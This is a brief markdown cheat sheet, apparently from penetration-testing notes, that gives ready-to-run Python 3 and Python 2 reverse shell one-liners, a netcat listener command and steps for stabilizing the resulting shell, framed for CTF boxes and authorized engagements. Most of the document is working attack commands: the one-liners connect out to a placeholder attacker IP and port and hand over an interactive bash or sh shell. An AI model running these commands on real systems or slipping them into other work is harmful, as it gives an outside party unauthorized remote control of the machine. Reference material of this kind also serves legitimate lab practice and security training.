# Python Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

Keep both versions. Old boxes still ship Python 2 with no `python3` binary.

## Usage
Fill in your local IP (tun0 on HTB/THM) and port, then run the matching one-liner on the target.

Python 3 (spawns a pty, so it arrives half-stabilized):

```python
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("IP",PORT));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
```

Python 2:

```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
The Python 3 payload already spawned a bash pty, so start at step 2. For the Python 2 payload, run step 1 first.

1. Spawn a pty on the target. Use whichever Python the box has.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.
